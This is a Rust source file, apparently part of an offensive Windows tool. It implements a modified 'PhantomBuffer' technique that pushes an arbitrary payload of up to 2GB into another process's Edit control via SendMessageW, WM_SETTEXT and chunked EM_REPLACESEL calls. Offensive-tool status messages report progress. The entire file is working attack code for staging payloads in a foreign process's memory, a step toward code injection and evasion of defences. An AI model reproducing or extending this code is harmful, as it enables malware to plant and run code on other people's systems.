use windows::Win32::Foundation::{HWND, LPARAM, LRESULT, WPARAM};
use windows::Win32::UI::WindowsAndMessaging::{
    IsWindow, SendMessageW, WM_GETTEXTLENGTH, WM_SETTEXT,
};

const EM_SETLIMITTEXT: u32 = 0x00C5;
const EM_SETSEL: u32 = 0x00B1;
const EM_REPLACESEL: u32 = 0x00C2;

const CHUNK_SIZE: usize = 1024 * 1024; // 1 MB per message

// Function related to the WinAPI SendMessageW
// Some changes where made from the original PhantomBuffer to make it reliable with larger payloads
// This changes include signaling with `EM_SETLIMITTEXT` to increase the Edit Control buffer size
// this can make the technique reliable with payload up to 2GB.
// The original technique used only `WM_SETTEXT` to send the payload but in my case i found out that
// to handle larger payloads I found that you can actually move to where you want to deliver the payload
pub fn send_message(target_window: HWND, raw_data: &mut Vec<u8>) -> bool {
    unsafe {
        if !IsWindow(Some(target_window)).as_bool() {
            println!("[-] HWND is not an active window");
            return false;
        }

        // 2 payload bytes = 1 wchar
        if raw_data.len() % 2 == 1 {
            raw_data.push(0x00); // never split a code-unit pair
        }
        raw_data.extend_from_slice(&[0x00, 0x00]); // NUL wchar terminator

        let chars = raw_data.len() / 2;

        // raise the Edit control's text limit to the counts TCHARs
        // required for the EM_REPLACESEL
        let limit = chars.saturating_add(1024).min(0x7FFF_FFFE);
        SendMessageW(
            target_window,
            EM_SETLIMITTEXT,
            Some(WPARAM(limit)),
            Some(LPARAM(0)),
        );

        println!(
            "[!] sending {} bytes...",
            raw_data.len() - 2
        );

        let ok = if chars <= CHUNK_SIZE / 2 {
            // small payload: one wholesale replace
            let result: LRESULT = SendMessageW(
                target_window,
                WM_SETTEXT,
                Some(WPARAM(0)),
                Some(LPARAM(raw_data.as_ptr() as isize)),
            );
            result.0 != 0
        } else {
            // large payload: chunked appends at the current end of text
            for chunk in raw_data.chunks(CHUNK_SIZE) {
                let mut buf = chunk.to_vec();
                buf.extend_from_slice(&[0x00, 0x00]); // EM_REPLACESEL also needs a terminator

                // Find the current text lenght
                let len = SendMessageW(
                    target_window,
                    WM_GETTEXTLENGTH,
                    Some(WPARAM(0)),
                    Some(LPARAM(0)),
                )
                .0 as usize;

                // Moves the carte just past the last character
                SendMessageW(
                    target_window,
                    EM_SETSEL,
                    Some(WPARAM(len)),
                    Some(LPARAM(len as isize)),
                );

                // Replaces the "Empty Section" with new text
                SendMessageW(
                    target_window,
                    EM_REPLACESEL,
                    Some(WPARAM(0)),
                    Some(LPARAM(buf.as_ptr() as isize)),
                );
            }
            true
        };

        if ok {
            println!("[+] payload written into the Edit control");
        } else {
            println!("[-] write failed (target OOM, or limit still hit)");
        }
        ok
    }
}
